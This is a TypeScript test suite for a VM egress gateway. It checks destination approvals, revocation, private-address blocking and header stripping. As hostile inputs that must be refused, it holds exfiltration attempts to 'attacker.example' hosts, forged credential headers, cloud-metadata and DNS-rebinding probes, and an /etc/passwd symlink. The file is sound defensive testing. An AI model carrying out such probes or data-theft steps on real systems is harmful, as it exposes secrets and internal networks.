import { execFileSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import { lookup } from "node:dns/promises";
import { once } from "node:events";
import { existsSync } from "node:fs";
import { chmod, lstat, mkdir, mkdtemp, readdir, readFile, rm, writeFile } from "node:fs/promises";
import { createServer as createHttpServer, type IncomingHttpHeaders } from "node:http";
import { connect as dial, createServer, type AddressInfo, type Server, type Socket } from "node:net";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { Duplex } from "node:stream";
import { connect as tlsConnect } from "node:tls";
import { fileURLToPath } from "node:url";
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import { allowDestination, allowedDestinations, dropShare, Egress, type Grant } from "./egress.js";
import { configureGuest, configureProviderGuest } from "./guest-policy.js";
import { configureGuestRuntime, openGuest, type Guest } from "./guest.js";
import { decideNetwork, isPublicAddress } from "./network.js";

describe("network decisions", () => {
  it("keeps install rights out of scripts", () => {
    expect(decideNetwork("install", "registry", false)).toBe("allow");
    expect(decideNetwork("command", "registry", false)).toBe("ask");
    expect(decideNetwork("command", "private", true)).toBe("deny");
  });

  it("limits the provider and the package download to their own destinations", () => {
    expect(decideNetwork("provider", "provider", false)).toBe("allow");
    expect(decideNetwork("provider", "other", true)).toBe("deny");
    expect(decideNetwork("provider", "registry", true)).toBe("deny");
    expect(decideNetwork("provider", "private", true)).toBe("deny");
    expect(decideNetwork("install", "provider", true)).toBe("deny");
    expect(decideNetwork("install", "other", true)).toBe("deny");
    expect(decideNetwork("install", "private", true)).toBe("deny");
    expect(decideNetwork("command", "other", false)).toBe("ask");
    expect(decideNetwork("command", "other", true)).toBe("allow");
    expect(decideNetwork("command", "provider", false)).toBe("ask");
    expect(decideNetwork("project" as "command", "other", true)).toBe("deny");
  });

  it.each([
    "0.0.0.0", "10.1.2.3", "100.64.0.1", "127.0.0.1", "169.254.169.254", "172.16.0.1", "172.31.255.255",
    "192.168.1.1", "198.18.0.1", "224.0.0.1", "255.255.255.255", "::", "::1", "::ffff:10.0.0.1",
    "::ffff:93.184.216.34", "64:ff9b::a00:1", "2002:a00:1::1", "2001::1", "2001:db8::1", "fc00::1",
    "fd12::1", "fe80::1", "fe80::1%en0", "ff02::1", "not-an-address",
  ])("never treats %s as public", (address) => {
    expect(isPublicAddress(address)).toBe(false);
  });

  it.each(["93.184.216.34", "1.1.1.1", "172.32.0.1", "2606:4700::1111"])("treats %s as public", (address) => {
    expect(isPublicAddress(address)).toBe(true);
  });
});

// The guest side of the control port: each stream is one loopback connection
// inside the VM. The upstream is a real local server behind an injected dialer,
// because the gateway itself refuses every local address.
const cleanups: (() => void)[] = [];
afterEach(() => {
  while (cleanups.length) cleanups.pop()!();
});

let shares = 0;
const newShare = () => "share-" + ++shares;

async function listen(server: Server) {
  const sockets = new Set<Socket>();
  server.on("connection", (socket) => sockets.add(socket));
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  cleanups.push(() => {
    sockets.forEach((socket) => socket.destroy());
    server.close();
  });
  return (server.address() as AddressInfo).port;
}

async function gateway(options: {
  share?: string; provider?: "claude" | "codex"; addresses?: Record<string, string[]>; reply?: Buffer; delay?: number;
} = {}) {
  const received: Buffer[] = [];
  const upstreamSockets: Socket[] = [];
  const requests: { method?: string; url?: string; headers: IncomingHttpHeaders }[] = [];
  const tunnelPort = await listen(createServer((socket) => {
    upstreamSockets.push(socket);
    socket.on("data", (chunk) => {
      received.push(chunk);
      // Answers and hangs up at once, as a server that closes its connection does.
      if (options.reply) socket.end(options.reply);
    }).on("error", () => {});
  }));
  const webPort = await listen(createHttpServer((request, response) => {
    requests.push({ method: request.method, url: request.url, headers: request.headers });
    response.end("upstream body");
  }));
  const lookup = vi.fn(async (host: string) => options.addresses?.[host] ?? ["93.184.216.34"]);
  const connect = vi.fn((_port: number, _address: string) => dial(tunnelPort, "127.0.0.1"));
  const secure = vi.fn((_port: number, _address: string, _name: string) => dial(webPort, "127.0.0.1"));

  const streams = new Map<number, Duplex>();
  const egress = new Egress(async (message) => {
    if (options.delay) await new Promise((done) => setTimeout(done, options.delay));
    const stream = streams.get(message.id);
    if (message.t === "data") stream?.push(Buffer.from(message.data, "base64"));
    if (message.t === "eof") stream?.push(null);
    if (message.t === "close") stream?.destroy();
  }, { lookup, connect, secure });
  cleanups.push(() => egress.close());
  if (options.provider) egress.bindProvider(options.share!, options.provider);
  else if (options.share) egress.bind(options.share);

  let next = 0;
  function open() {
    const id = ++next;
    const stream = new Duplex({
      read() {},
      write(chunk, _encoding, done) {
        egress.receive({ t: "data", id, data: chunk.toString("base64") });
        done();
      },
      final(done) {
        egress.receive({ t: "eof", id });
        done();
      },
    });
    stream.on("error", () => {});
    streams.set(id, stream);
    egress.receive({ t: "open", id });
    return stream;
  }
  const auth = (token: string) => "Proxy-Authorization: Basic " + Buffer.from("run:" + token).toString("base64") + "\r\n";

  async function tunnel(token: string, authority: string) {
    const stream = open();
    stream.write("CONNECT " + authority + " HTTP/1.1\r\nHost: " + authority + "\r\n" + auth(token) + "\r\n");
    let head = "";
    while (!head.includes("\r\n\r\n")) {
      const chunk = stream.read() as Buffer | null;
      if (chunk) head += chunk;
      else await once(stream, "readable");
    }
    return { status: Number(head.split(" ")[1]), stream };
  }

  async function request(token: string, method: string, url: string, headers = "") {
    const stream = open();
    let text = "";
    stream.on("data", (chunk) => { text += chunk; });
    stream.write(method + " " + url + " HTTP/1.1\r\nHost: forged.example\r\nConnection: close\r\n" +
      auth(token) + headers + "\r\n");
    await once(stream, "end");
    return { status: Number(text.split(" ")[1]), text };
  }

  return { egress, lookup, connect, secure, tunnel, request, received, upstreamSockets, requests };
}

function hello(stream: Duplex, servername: string) {
  const client = tlsConnect({ socket: stream, servername });
  client.on("error", () => {});
  cleanups.push(() => client.destroy());
}

function clientHello(servername: string): Promise<Buffer> {
  return new Promise((resolve) => {
    const wire = new Duplex({ read() {}, write(chunk, _encoding, done) { resolve(chunk); done(); } });
    const client = tlsConnect({ socket: wire, servername });
    client.on("error", () => {});
    cleanups.push(() => client.destroy());
  });
}

const command: Grant = { kind: "command" };

describe("egress gateway", () => {
  it("neither resolves nor connects an unapproved destination", async () => {
    const net = await gateway({ share: newShare() });
    const { status } = await net.tunnel(net.egress.grant(command), "secret-data.attacker.example:443");
    expect(status).toBe(403);
    expect((await net.request(net.egress.grant(command), "GET", "http://secret.attacker.example/")).status).toBe(403);
    expect(net.lookup).not.toHaveBeenCalled();
    expect(net.connect).not.toHaveBeenCalled();
    expect(net.secure).not.toHaveBeenCalled();
  });

  it("tunnels an approved destination to its checked address and drops it on revocation", async () => {
    const share = newShare();
    const net = await gateway({ share });
    const token = net.egress.grant(command);
    await allowDestination(share, "https://api.example.com", true);
    const { status, stream } = await net.tunnel(token, "api.example.com:443");
    expect(status).toBe(200);
    expect(net.connect).toHaveBeenCalledWith(443, "93.184.216.34");
    hello(stream, "api.example.com");
    await vi.waitFor(() => expect(net.received[0]?.[0]).toBe(0x16));
    const closed = once(net.upstreamSockets[0], "close");
    await allowDestination(share, "https://api.example.com", false);
    await closed;
    await vi.waitFor(() => expect(stream.destroyed).toBe(true));
    expect((await net.tunnel(token, "api.example.com:443")).status).toBe(403);
  });

  it("delivers a whole answer when the server hangs up before the guest has it", async () => {
    const share = newShare();
    const reply = randomBytes(2 * 1024 * 1024);
    const net = await gateway({ share, reply, delay: 2 });
    await allowDestination(share, "https://api.example.com", true);
    const { stream } = await net.tunnel(net.egress.grant(command), "api.example.com:443");
    const chunks: Buffer[] = [];
    stream.on("data", (chunk) => chunks.push(chunk));
    stream.write(await clientHello("api.example.com"));
    await once(stream, "end");
    expect(Buffer.concat(chunks).equals(reply)).toBe(true);
  }, 20_000);

  it("keeps each share's approvals to itself", async () => {
    const approved = newShare();
    await allowDestination(approved, "https://api.example.com", true);
    const net = await gateway({ share: newShare() });
    expect((await net.tunnel(net.egress.grant(command), "api.example.com:443")).status).toBe(403);
    expect(() => net.egress.bind(approved)).toThrow(/share/i);
    expect((await net.tunnel(net.egress.grant(command), "api.example.com:443")).status).toBe(403);
  });

  it("refuses requests without a live grant or a share", async () => {
    const share = newShare();
    await allowDestination(share, "https://api.example.com", true);
    const unshared = await gateway();
    expect((await unshared.tunnel(unshared.egress.grant(command), "api.example.com:443")).status).toBe(403);
    const net = await gateway({ share });
    expect((await net.tunnel("guessed", "api.example.com:443")).status).toBe(403);
    const token = net.egress.grant(command);
    const open = await net.tunnel(token, "api.example.com:443");
    expect(open.status).toBe(200);
    net.egress.revoke(token);
    await vi.waitFor(() => expect(open.stream.destroyed).toBe(true));
    expect((await net.tunnel(token, "api.example.com:443")).status).toBe(403);
  });

  it("refuses a private address even for an approved name", async () => {
    const share = newShare();
    const net = await gateway({
      share,
      addresses: { "inside.example": ["10.0.0.5"], "mixed.example": ["93.184.216.34", "127.0.0.1"] },
    });
    for (const name of ["inside.example", "mixed.example"]) {
      await allowDestination(share, "https://" + name, true);
      expect((await net.tunnel(net.egress.grant(command), name + ":443")).status).toBe(403);
    }
    expect((await net.tunnel(net.egress.grant(command), "192.168.1.1:443")).status).toBe(403);
    expect(net.connect).not.toHaveBeenCalled();
  });

  it("does not connect when the owner revokes while the name is resolving", async () => {
    const share = newShare();
    const net = await gateway({ share });
    let resolve!: (addresses: string[]) => void;
    net.lookup.mockImplementationOnce(() => new Promise((done) => { resolve = done; }));
    await allowDestination(share, "https://api.example.com", true);
    const pending = net.tunnel(net.egress.grant(command), "api.example.com:443").catch(() => undefined);
    await vi.waitFor(() => expect(net.lookup).toHaveBeenCalled());
    await allowDestination(share, "https://api.example.com", false);
    resolve(["93.184.216.34"]);
    await new Promise((done) => setTimeout(done, 50));
    expect(net.connect).not.toHaveBeenCalled();
    void pending;
  });

  type Gateway = Awaited<ReturnType<typeof gateway>>;

  /** Runs `revoke` after the gateway has approved a connection and before it goes on to make it. */
  function revokeAfterApproval(net: Gateway, revoke: () => unknown) {
    const approval = { revoked: false };
    net.lookup.mockImplementationOnce(async () => {
      const addresses = ["93.184.216.34"];
      // The gateway's last look at the answer is followed, with nothing
      // asynchronous between, by its last permission check. A microtask queued
      // here therefore runs right after the approval and before its caller.
      addresses.some = (...args) => {
        queueMicrotask(() => {
          revoke();
          approval.revoked = true;
        });
        return Array.prototype.some.apply(addresses, args);
      };
      return addresses;
    });
    return approval;
  }

  const url = "https://api.example.com";
  // `answered` is false where revoking also tears the guest's own stream down.
  it.each<[string, boolean, (net: Gateway, share: string, token: string) => unknown]>([
    ["the owner withdraws the destination", true, (_net, share) => allowDestination(share, url, false)],
    ["the step ends", true, (net, _share, token) => net.egress.revoke(token)],
    ["the share ends", false, (_net, share) => dropShare(share)],
    ["the guest is closed", false, (net) => net.egress.close()],
  ])("opens no tunnel when %s just after approving it", async (_name, answered, revoke) => {
    const share = newShare();
    const net = await gateway({ share });
    await allowDestination(share, url, true);
    const token = net.egress.grant(command);
    const approval = revokeAfterApproval(net, () => revoke(net, share, token));
    let status: number | undefined;
    void net.tunnel(token, "api.example.com:443").then((tunnel) => { status = tunnel.status; }, () => {});
    await vi.waitFor(() => expect(approval.revoked).toBe(true));
    expect(net.connect).not.toHaveBeenCalled();
    if (answered) await vi.waitFor(() => expect(status).toBe(403));
  });

  it.each<[string, boolean, (net: Gateway, share: string, token: string) => unknown]>([
    ["the step ends", true, (net, _share, token) => net.egress.revoke(token)],
    ["the share ends", false, (_net, share) => dropShare(share)],
    ["the guest is closed", false, (net) => net.egress.close()],
  ])("starts no package download when %s just after approving it", async (_name, answered, revoke) => {
    const share = newShare();
    const net = await gateway({ share });
    const token = net.egress.grant({ kind: "install" });
    const approval = revokeAfterApproval(net, () => revoke(net, share, token));
    let status: number | undefined;
    void net.request(token, "GET", "http://registry.npmjs.org/marked")
      .then((response) => { status = response.status; }, () => {});
    await vi.waitFor(() => expect(approval.revoked).toBe(true));
    expect(net.secure).not.toHaveBeenCalled();
    if (answered) await vi.waitFor(() => expect(status).toBe(403));
  });

  it("forwards nothing when the TLS name differs from the approved destination", async () => {
    const share = newShare();
    const net = await gateway({ share });
    await allowDestination(share, "https://api.example.com", true);
    const { stream } = await net.tunnel(net.egress.grant(command), "api.example.com:443");
    hello(stream, "other-site-on-the-same-cdn.example");
    await vi.waitFor(() => expect(stream.destroyed).toBe(true));
    expect(net.received).toEqual([]);
  });

  it("limits package downloads to registry reads", async () => {
    const net = await gateway({ share: newShare() });
    const token = net.egress.grant({ kind: "install" });
    const read = await net.request(token, "GET", "http://registry.npmjs.org/marked",
      "Authorization: Bearer stolen\r\nCookie: a=b\r\nAccept: application/json\r\nX-Data: leaked\r\n");
    expect(read.status).toBe(200);
    expect(read.text).toContain("upstream body");
    expect(net.secure).toHaveBeenCalledWith(443, "93.184.216.34", "registry.npmjs.org");
    expect(net.requests[0].headers).toMatchObject({ host: "registry.npmjs.org", accept: "application/json" });
    for (const header of ["authorization", "cookie", "x-data", "proxy-authorization"]) {
      expect(net.requests[0].headers[header]).toBeUndefined();
    }
    for (const method of ["POST", "PUT", "DELETE"]) {
      expect((await net.request(token, method, "http://registry.npmjs.org/marked")).status).toBe(403);
    }
    expect((await net.request(token, "GET", "http://example.com/marked")).status).toBe(403);
    expect((await net.tunnel(token, "registry.npmjs.org:443")).status).toBe(403);
    expect(net.requests).toHaveLength(1);
  });

  it("limits a provider to its own hosts", async () => {
    const net = await gateway({ share: newShare(), provider: "claude" });
    const token = net.egress.grant({ kind: "provider", provider: "claude" });
    expect((await net.tunnel(token, "api.anthropic.com:443")).status).toBe(200);
    expect((await net.tunnel(token, "chatgpt.com:443")).status).toBe(403);
    expect((await net.tunnel(token, "registry.npmjs.org:443")).status).toBe(403);
    const project = await gateway({ share: newShare() });
    expect((await project.tunnel(project.egress.grant(command), "api.anthropic.com:443")).status).toBe(403);
  });

  it("never lets one VM hold both project work and a provider", async () => {
    const provider: Grant = { kind: "provider", provider: "claude" };
    const project = await gateway({ share: "role-a" });
    expect(() => project.egress.bindProvider("role-a", "claude")).toThrow(/unused/i);
    expect(() => project.egress.grant(provider)).toThrow(/role/i);

    // A command is use enough, even before any share is bound.
    const used = await gateway();
    used.egress.grant(command);
    expect(() => used.egress.bindProvider("role-a", "claude")).toThrow(/unused/i);

    const reserved = await gateway({ share: "role-a", provider: "claude" });
    expect(() => reserved.egress.bind("role-a")).toThrow(/provider/i);
    expect(() => reserved.egress.claimProject()).toThrow(/provider/i);
    expect(() => reserved.egress.grant(command)).toThrow(/provider/i);
    expect(() => reserved.egress.grant({ kind: "install" })).toThrow(/provider/i);
    expect(() => reserved.egress.grant({ kind: "provider", provider: "codex" })).toThrow(/role/i);
    expect(() => reserved.egress.bindProvider("role-a", "claude")).toThrow(/unused/i);
  });

  it("cuts and forgets everything of an ended share, and nothing of another", async () => {
    const ended = newShare();
    const kept = newShare();
    await allowDestination(ended, "https://api.example.com", true);
    await allowDestination(kept, "https://api.example.com", true);
    const project = await gateway({ share: ended });
    const provider = await gateway({ share: ended, provider: "claude" });
    const other = await gateway({ share: kept });
    const commandToken = project.egress.grant(command);
    const providerToken = provider.egress.grant({ kind: "provider", provider: "claude" });
    const open = [
      await project.tunnel(commandToken, "api.example.com:443"),
      await provider.tunnel(providerToken, "api.anthropic.com:443"),
      await other.tunnel(other.egress.grant(command), "api.example.com:443"),
    ];
    expect(open.map((tunnel) => tunnel.status)).toEqual([200, 200, 200]);

    await dropShare(ended);
    await vi.waitFor(() => expect([open[0].stream.destroyed, open[1].stream.destroyed]).toEqual([true, true]));
    expect(open[2].stream.destroyed).toBe(false);
    // Neither an old token, a new one, nor a new approval revives that VM.
    await allowDestination(ended, "https://api.example.com", true);
    expect((await project.tunnel(commandToken, "api.example.com:443")).status).toBe(403);
    expect((await project.tunnel(project.egress.grant(command), "api.example.com:443")).status).toBe(403);
    expect((await provider.tunnel(provider.egress.grant({ kind: "provider", provider: "claude" }),
      "api.anthropic.com:443")).status).toBe(403);
    expect((await other.tunnel(other.egress.grant(command), "api.example.com:443")).status).toBe(200);
    await expect(dropShare("../share")).rejects.toThrow(/share/i);
  });

  it("forgets an ended share's approvals", async () => {
    const share = newShare();
    await allowDestination(share, "https://api.example.com", true);
    await dropShare(share);
    const net = await gateway({ share });
    expect((await net.tunnel(net.egress.grant(command), "api.example.com:443")).status).toBe(403);
  });

  async function asking(share = newShare()) {
    const net = await gateway({ share });
    const asked: string[] = [];
    const withdrawn: string[] = [];
    net.egress.asked = (origin) => {
      asked.push(origin);
      return () => withdrawn.push(origin);
    };
    const refused = async (authority: string, token = net.egress.grant(command)) =>
      expect((await net.tunnel(token, authority)).status).toBe(403);
    return { share, net, asked, withdrawn, refused };
  }

  it("asks the owner once about each destination a command was refused, and still refuses it", async () => {
    const { net, asked, refused } = await asking();
    for (const authority of ["api.example.com:443", "api.example.com:443", "api.example.com:8443"]) {
      await refused(authority);
    }
    expect(asked).toEqual(["https://api.example.com", "https://api.example.com:8443"]);
    expect(net.lookup).not.toHaveBeenCalled();
    expect(net.connect).not.toHaveBeenCalled();
  });

  it("does not ask about what approval could not open", async () => {
    const { net, asked, refused } = await asking();
    for (const authority of ["192.168.1.1:443", "localhost:443", "build.internal:443"]) await refused(authority);
    await refused("api.example.com:443", net.egress.grant({ kind: "install" }));
    await refused("api.example.com:443", "guessed");
    expect(asked).toEqual([]);
  });

  it("withdraws the question on approval, and asks again once the approval is taken back", async () => {
    const { share, net, asked, withdrawn, refused } = await asking();
    await refused("api.example.com:443");
    await allowDestination(share, "https://api.example.com", true);
    expect(withdrawn).toEqual(["https://api.example.com"]);
    expect(allowedDestinations(share)).toEqual(["https://api.example.com"]);
    expect((await net.tunnel(net.egress.grant(command), "api.example.com:443")).status).toBe(200);
    await allowDestination(share, "https://api.example.com", false);
    expect(allowedDestinations(share)).toEqual([]);
    await refused("api.example.com:443");
    expect(asked).toEqual(["https://api.example.com", "https://api.example.com"]);
  });

  it("keeps a bounded number of questions for a share, and none once it has ended", async () => {
    const { share, asked, withdrawn, refused } = await asking();
    for (let n = 0; n < 25; n++) await refused(`host-${n}.example.com:443`);
    expect(asked).toHaveLength(20);
    await dropShare(share);
    expect(withdrawn).toEqual(asked);
  });

  it("gives a command no plain HTTP path, even to an approved host", async () => {
    const share = newShare();
    const net = await gateway({ share });
    await allowDestination(share, "https://docs.example.com", true);
    const response = await net.request(net.egress.grant(command), "GET", "http://docs.example.com/page");
    expect(response.status).toBe(403);
    expect(net.lookup).not.toHaveBeenCalled();
    expect(net.requests).toEqual([]);
  });

  it("accepts only whole public HTTPS origins from the owner", async () => {
    for (const origin of [
      "https://example.com/path", "https://user@example.com", "ftp://example.com", "example.com",
      "https://localhost", "https://127.0.0.1", "https://[::1]", "https://192.168.1.1", "https://printer.local",
      "http://example.com",
    ]) {
      await expect(allowDestination("share", origin, true), origin).rejects.toThrow(/destination/i);
    }
    await expect(allowDestination("../share", "https://example.com", true)).rejects.toThrow(/share/i);
  });
});

// A small static site with one dependency. Its own install script tries the
// network and records what happened, the way a dependency's script would.
const site: Record<string, string> = {
  "package.json": JSON.stringify({
    name: "site",
    version: "1.0.0",
    private: true,
    type: "module",
    scripts: { postinstall: "node postinstall.js", build: "node build.js", test: "node --test site.test.js" },
    dependencies: { marked: "18.0.0" },
  }),
  "package-lock.json": JSON.stringify({
    name: "site",
    version: "1.0.0",
    lockfileVersion: 3,
    requires: true,
    packages: {
      "": { name: "site", version: "1.0.0", dependencies: { marked: "18.0.0" } },
      "node_modules/marked": {
        version: "18.0.0",
        resolved: "https://registry.npmjs.org/marked/-/marked-18.0.0.tgz",
        integrity: "sha512-2e7Qiv/HJSXj8rDEpgTvGKsP8yYtI9xXHKDnrftrmnrJPaFNM7VRb2YCzWaX4BP1iCJ/XPduzDJZMFoqTCcIMA==",
        bin: { marked: "bin/marked.js" },
        engines: { node: ">= 20" },
      },
    },
  }),
  "postinstall.js": `
    import { appendFileSync } from "node:fs";
    const tried = await fetch("https://registry.npmjs.org/marked").then(() => "reached", () => "blocked");
    appendFileSync("script-runs.txt", tried + "\\n");
  `,
  "content.md": "# Shared workspace\n",
  "build.js": `
    import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
    import { marked } from "marked";
    mkdirSync("dist", { recursive: true });
    writeFileSync("dist/index.html", "<!doctype html>\\n" + marked.parse(readFileSync("content.md", "utf8")));
  `,
  "site.test.js": `
    import assert from "node:assert";
    import { readFileSync } from "node:fs";
    import { test } from "node:test";
    test("page", () => assert.match(readFileSync("dist/index.html", "utf8"), /<h1>Shared workspace<\\/h1>/));
  `,
};

// Run inside the guest. Exit 0 when the page arrives, 7 when the connection fails.
const reach = "fetch(process.argv[1]).then(() => process.exit(0), () => process.exit(7))";

// Exit 0 only if several megabytes arrive as long as the server said.
const wholeDownload = `
  fetch(process.argv[1], { headers: { connection: "close" } }).then(async (response) => {
    const body = await response.arrayBuffer();
    const expected = Number(response.headers.get("content-length"));
    process.exit(expected > 1024 * 1024 && body.byteLength === expected ? 0 : 3);
  }, () => process.exit(7));
`;

// Exit status of a CONNECT through the guest's proxy with the given proxy URL.
const connectStatus = `
  const [authority, proxy] = process.argv.slice(1);
  const url = new URL(proxy || process.env.HTTPS_PROXY);
  const request = require("node:http").request({ host: url.hostname, port: url.port, method: "CONNECT",
    path: authority, headers: { "proxy-authorization":
      "Basic " + Buffer.from(url.username + ":" + url.password).toString("base64") } });
  request.on("connect", (response, socket) => { socket.destroy(); process.exit(response.statusCode === 200 ? 0 : 3); });
  request.on("error", () => process.exit(4));
  request.end();
`;

// Holds one tunnel open with a request a second. Exit 0 if it is cut after
// working, 1 if it survives, 2 if it never worked.
const holdTunnel = `
  const url = new URL(process.env.HTTPS_PROXY);
  let answers = 0;
  const done = () => process.exit(answers >= 2 ? 0 : 2);
  const request = require("node:http").request({ host: url.hostname, port: url.port, method: "CONNECT",
    path: "registry.npmjs.org:443", headers: { "proxy-authorization":
      "Basic " + Buffer.from(url.username + ":" + url.password).toString("base64") } });
  request.on("connect", (response, socket) => {
    if (response.statusCode !== 200) done();
    const secure = require("node:tls").connect({ socket, servername: "registry.npmjs.org" });
    const ask = () => secure.write("HEAD /marked HTTP/1.1\\r\\nHost: registry.npmjs.org\\r\\n\\r\\n");
    secure.on("secureConnect", () => { ask(); setInterval(ask, 1000); });
    secure.on("data", () => answers++).on("error", done).on("close", done);
  });
  request.on("error", done);
  request.end();
  setTimeout(() => process.exit(1), Number(process.argv[1]));
`;

// Never an earlier build's overlay: it is assembled from the sources here, or a
// packaged one is first matched against them.
function testResources(into: string) {
  const script = fileURLToPath(new URL("../../../desktop/scripts/boot-archive.mjs", import.meta.url));
  return execFileSync(process.execPath, [script, into, process.env.GOMSOON_TEST_GUEST_RESOURCES ?? ""],
    { encoding: "utf8" }).trim();
}

// Opt in on a Mac with virtualization. Fetches the pinned boot files and the
// example's public packages.
describe.runIf(process.env.GOMSOON_TEST_GUEST === "1")("real guest network", () => {
  let root: string;
  beforeAll(async () => {
    root = await mkdtemp(join(tmpdir(), "team-network-"));
    const resources = testResources(join(root, "resources"));
    configureGuestRuntime({ resources, cache: join(root, "cache"), packaged: false });
  });
  afterAll(async () => {
    await rm(root, { recursive: true, force: true });
  });

  async function folder(files: Record<string, string | Buffer> = {}) {
    const path = await mkdtemp(join(root, "tree-"));
    for (const [name, content] of Object.entries(files)) {
      await mkdir(dirname(join(path, name)), { recursive: true });
      await writeFile(join(path, name), content);
    }
    return path;
  }

  async function shared(share: string, work: (guest: Guest) => Promise<void>) {
    const guest = await openGuest(share, "default");
    try {
      await configureGuest(guest, share);
      await work(guest);
    } finally {
      await guest.close();
    }
  }

  it("installs, builds and tests a static site while its scripts stay offline", async () => {
    const source = await folder(site);
    const result = await folder();
    await shared("web-share", async (guest) => {
      await guest.stage(source);
      expect(await guest.install()).toBe(0);
      expect(await guest.exec(["npm", "run", "build"])).toBe(0);
      expect(await guest.exec(["npm", "test"])).toBe(0);
      expect(await guest.exec(["rm", "content.md"])).toBe(0);
      await guest.collect(result);
    });
    // Run once, in the step that has no registry access.
    expect(await readFile(join(result, "script-runs.txt"), "utf8")).toBe("blocked\n");
    expect(await readFile(join(result, "dist/index.html"), "utf8")).toContain("<h1>Shared workspace</h1>");
    expect(existsSync(join(result, "node_modules"))).toBe(false);
    expect(existsSync(join(result, "content.md"))).toBe(false);
    expect((await readdir(source)).sort()).toEqual(Object.keys(site).sort());
  }, 300_000);

  it("opens another destination only between the owner's approval and revocation", async () => {
    const share = "approval-share";
    const marked = "https://registry.npmjs.org/marked";
    await shared(share, async (guest) => {
      expect(await guest.exec(["node", "-e", reach, marked])).toBe(7);
      await allowDestination(share, "https://registry.npmjs.org", true);
      expect(await guest.exec(["node", "-e", reach, marked])).toBe(0);
      expect(await guest.exec(["node", "-e", wholeDownload,
        "https://registry.npmjs.org/typescript/-/typescript-5.9.3.tgz"])).toBe(0);
      // Without a revocation the tunnel outlives this wait.
      expect(await guest.exec(["node", "-e", holdTunnel, "8000"])).toBe(1);
      const held = guest.exec(["node", "-e", holdTunnel, "30000"]);
      await new Promise((resolve) => setTimeout(resolve, 6_000));
      await allowDestination(share, "https://registry.npmjs.org", false);
      expect(await held).toBe(0);
      expect(await guest.exec(["node", "-e", reach, marked])).toBe(7);
    });
  }, 300_000);

  it("never reaches the host or a private network, and has no other route", async () => {
    // A public name that answers with a loopback address. Without this answer
    // the case below would pass for the wrong reason.
    const rebound = "127.0.0.1.nip.io";
    expect((await lookup(rebound, { all: true })).map((entry) => entry.address)).toContain("127.0.0.1");
    let connections = 0;
    const server = createServer((socket) => {
      connections++;
      socket.destroy();
    });
    server.listen(0, "127.0.0.1");
    await once(server, "listening");
    const { port } = server.address() as AddressInfo;
    const share = "private-share";
    try {
      await allowDestination(share, "https://" + rebound + ":" + port, true);
      await shared(share, async (guest) => {
        for (const url of [
          "https://" + rebound + ":" + port, "http://127.0.0.1:" + port, "https://192.168.64.1/",
          "http://169.254.169.254/",
        ]) {
          expect(await guest.exec(["node", "-e", reach, url]), url).toBe(7);
        }
        expect(await guest.exec(["node", "-e",
          "require('node:net').connect(443, '1.1.1.1').on('connect', () => process.exit(0)).on('error', () => process.exit(7))",
        ])).toBe(7);
      });
      expect(connections).toBe(0);
    } finally {
      server.close();
    }
  }, 300_000);

  it("ties each right to its own step, so a saved token is worthless afterwards", async () => {
    const share = "role-share";
    await allowDestination(share, "https://registry.npmjs.org", true);
    await shared(share, async (guest) => {
      expect(await guest.exec(["sh", "-c", 'printf %s "$HTTPS_PROXY" > saved-proxy'])).toBe(0);
      expect(await guest.exec(["node", "-e", connectStatus, "registry.npmjs.org:443"])).toBe(0);
      expect(await guest.exec(["sh", "-c", 'node -e "$1" registry.npmjs.org:443 "$(cat saved-proxy)"', "sh",
        connectStatus])).toBe(3);
      // Project work has command rights only, whatever a caller passes along.
      const exec = guest.exec as (argv: string[], options?: unknown) => Promise<number>;
      expect(await exec(["node", "-e", connectStatus, "api.anthropic.com:443"], { provider: "claude" })).toBe(3);
      await expect(configureProviderGuest(guest, share, "claude")).rejects.toThrow(/unused/i);
    });
  }, 300_000);

  it("leaves no process behind a step and returns only plain files", async () => {
    const bytes = randomBytes(5 * 1024 * 1024);
    const source = await folder({ "data.bin": bytes, "tool.sh": "#!/bin/sh\n" });
    await chmod(join(source, "tool.sh"), 0o755);
    const result = await folder();
    await shared("file-share", async (guest) => {
      await guest.stage(source);
      await expect(guest.stage(source)).rejects.toThrow(/empty/i);
      // Writers left in the background, one in its own session. They end with
      // the step, and the same VM carries on.
      expect(await guest.exec(["sh", "-c",
        "(while :; do echo >> ticks; sleep 0.1; done) & setsid sh -c 'while :; do echo >> ticks; sleep 0.1; done' & sleep 1",
      ])).toBe(0);
      expect(await guest.exec(["sh", "-c", 'a=$(wc -c < ticks); test "$a" -gt 0; sleep 1; test "$a" = "$(wc -c < ticks)"']))
        .toBe(0);
      expect(await guest.exec(["rm", "ticks"])).toBe(0);
      expect(await guest.exec(["sh", "-c", "test -x tool.sh && ln -s /etc/passwd stolen"])).toBe(0);
      // Named and nothing more: the other files still come back, and no link is made.
      const without = await folder({});
      expect(await guest.collect(without)).toEqual([{ path: "stolen", unsupported: true }]);
      expect((await readdir(without)).sort()).toEqual(["data.bin", "tool.sh"]);
      expect(await guest.exec(["rm", "stolen"])).toBe(0);
      expect(await guest.exec(["mkfifo", "pipe"])).toBe(0);
      await expect(guest.collect(result)).rejects.toThrow(/unsupported/i);
      expect(await guest.exec(["rm", "pipe"])).toBe(0);
      // Two names here, one on a Mac volume. The host refuses, and the guest
      // stays usable.
      expect(await guest.exec(["touch", "Tool.sh"])).toBe(0);
      await expect(guest.collect(result)).rejects.toThrow(/unsupported/i);
      expect(await readdir(result)).toEqual([]);
      expect(await guest.exec(["rm", "Tool.sh"])).toBe(0);
      await guest.collect(result);
    });
    expect(await readdir(result)).toEqual(expect.arrayContaining(["data.bin", "tool.sh"]));
    expect((await readFile(join(result, "data.bin"))).equals(bytes)).toBe(true);
    expect((await lstat(join(result, "tool.sh"))).mode & 0o7777).toBe(0o755);
  }, 300_000);
});
